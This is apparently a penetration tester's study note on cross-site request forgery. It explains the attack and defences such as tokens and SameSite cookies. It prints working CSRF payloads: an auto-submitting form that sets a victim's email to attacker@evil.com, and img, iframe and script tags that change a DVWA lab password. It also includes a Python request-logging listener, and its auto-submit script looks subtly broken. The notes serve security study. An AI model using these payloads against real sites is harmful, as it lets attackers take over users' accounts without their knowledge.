# Cross-site Request Forgery (CSRF / XSRF)

> Cross-site Request Forgery (CSRF) is a web security attack where an attacker tricks an authenticated user into submitting unauthorized commands to a web application where they are logged in.

## How CSRF Works

- An attacker creates a malicious form or script that submits a request to a target website with the user's credentials (usually stored in cookies). For example:

```html
<form action="https://vulnerable-website.com/email/change" method="POST">
  <input type="hidden" name="email" value="attacker@evil.com" />
</form>
<script>
  document.forms.submit();
</script>
```

> If the user is logged into the website, their browser automatically includes their authentication cookie, and the website processes the malicious request as legitimate.

## CSRF Prevention

Common prevention methods include:

- Embedding unique CSRF tokens within forms and verifying them on the server.

- Checking the `Referer` or custom HTTP headers.

- Using the `SameSite` cookie attribute to restrict cookies being sent cross-site.

- Requiring non-simple requests via JavaScript `fetch()` with custom headers.

## Example of a CSRF Token in a Form

```html
<form action="/transfer" method="POST">
  <input type="hidden" name="amount" value="100" />
  <input type="hidden" name="csrf_token" value="random-generated-token" />
  <button type="submit">Transfer</button>
</form>
```

- The server only processes the request if the `csrf_token` received matches the token it generated previously.

- This example outlines the basic mechanism of CSRF attacks and defenses, illustrating how attackers exploit trust and how sites can verify genuine requests.

## CSRF Trigger Tags

CSRF trigger tags are HTML elements used by attackers to automatically send forged requests to a vulnerable site when a victim loads a malicious page, exploiting the browser's automatic credential inclusion. These tags bypass user interaction for simple requests like GET or certain POSTs. The provided examples target a DVWA (Damn Vulnerable Web Application) instance to change a password.

### Common Trigger Tags and Examples

Attackers embed these tags in malicious HTML pages, emails, or forums to trigger CSRF without victim awareness.

- `<img>` tag: Triggers GET requests via the `src` attribute, ideal for state-changing GET endpoints.

```html
<img src="http://192.0.2.45/dvwa/vulnerabilities/csrf/?password_new=password123&password_conf=password123&Change=Change">
```

> The browser loads the "image," sending parameters that alter the password.

- `<iframe>` tag: Loads the target URL in a hidden frame, executing GET requests with parameters.

```html
<iframe src="http://192.0.2.45/dvwa/vulnerabilities/csrf/?password_new=password123&password_conf=password123&Change=Change"></iframe>
```

> Often styled with zero dimensions to stay invisible while triggering the action.

- `<script>` tag: Loads JavaScript from the target via `src`, but less reliable for non-JS responses; better for dynamic exploits.

```js
<script type="text/javascript" src="http://192.0.2.45/dvwa/vulnerabilities/csrf/?password_new=password123&password_conf=password123&Change=Change"></script>
```

> Can execute if the endpoint returns valid JS, though typically used with forms for POSTs.


## Why These Work and Limitations

Browsers fetch these resources cross-origin without CORS blocks for simple requests, attaching session cookies automatically. They fail against CSRF tokens, POST-only endpoints requiring custom headers, or SameSite=Strict cookies. For POSTs, attackers combine with `<form>` and JavaScript auto-submit.

## Same Site Cookies

SameSite cookies refer to an HTTP cookie attribute that controls whether cookies are sent with cross-site requests, helping mitigate attacks like CSRF and enhancing privacy by distinguishing first-party (same-site) from third-party contexts.

### Attribute Values

- **Strict**: Cookies are sent only for same-site requests, blocking them entirely on cross-site navigation or subrequests for maximum security.

- **Lax**: Cookies are withheld on cross-site subrequests (e.g., images, scripts) but sent for top-level GET navigations like link clicks; this is the default in most browsers if unspecified.

- **None**: Allows cookies in all cross-site contexts but requires the Secure flag and HTTPS; used for third-party features like analytics or embeds.


### Key Benefits

SameSite reduces cross-site request forgery (CSRF) by limiting when browsers include cookies in requests from external sites. It also aligns with modern browser policies, where Lax is increasingly default to balance usability and security. Developers set it via the Set-Cookie header, e.g., `Set-Cookie: key=value; SameSite=Lax`.

## HTTP Logging Server (GET + POST)

```bash
vim HTTP-Logging-Server.py
```

```python3
#!/usr/bin/env python3
from http.server import HTTPServer, SimpleHTTPRequestHandler
import logging
from datetime import datetime

LOG_FILE = "requests.log"

def log_to_file(message: str):
    """Append logs to requests.log with timestamp."""
    timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with open(LOG_FILE, "a") as f:
        f.write(f"[{timestamp}] {message}\n")


class LoggingHandler(SimpleHTTPRequestHandler):

    def log_message(self, format, *args):
        """Override default logging to include our log file."""
        message = format % args
        print(message)
        log_to_file(message)

    def do_GET(self):
        print("\n=== GET Request ===")
        print("Headers received:")
        print(self.headers)

        log_to_file("\n=== GET Request ===")
        log_to_file(f"Headers:\n{self.headers}")

        # Serve files normally
        super().do_GET()

    def do_POST(self):
        print("\n=== POST Request ===")
        print("Headers received:")
        print(self.headers)

        log_to_file("\n=== POST Request ===")
        log_to_file(f"Headers:\n{self.headers}")

        # Read body
        content_length = int(self.headers.get('Content-Length', 0))
        body_bytes = self.rfile.read(content_length)
        body_text = body_bytes.decode('utf-8', errors="replace")

        print("Body received:")
        print(body_text)

        log_to_file(f"Body:\n{body_text}")

        # Respond with OK
        self.send_response(200)
        self.send_header("Content-Type", "text/plain")
        self.end_headers()
        self.wfile.write(b"POST received\n")


if __name__ == "__main__":
    server_address = ('0.0.0.0', 80)
    httpd = HTTPServer(server_address, LoggingHandler)

    print("====================================")
    print(" HTTP Logging Server Running")
    print(" Listening on port 80")
    print(" Logs saved to requests.log")
    print("====================================")

    try:
        httpd.serve_forever()
    except KeyboardInterrupt:
        print("\nShutting down server...")
        httpd.server_close()
```
## Related
- [[Session-Management/Session-Management|Session Management]] — CSRF exploits session cookies; the SameSite attribute covered here belongs in the session security model
- [[Cross-Site-Scripting(XSS)]] — XSS can steal CSRF tokens, bypassing the primary defense described in this note
- [[Same-Origin-Policy]] — SOP is the browser security boundary that CSRF circumvents by exploiting cross-origin cookie inclusion
- [[Authentication-Testing]] — CSRF bypass maps to OWASP Authentication Schema Bypass testing (4.4.4)
- [[Web-Application-Penetration-Test]] — parent MOC
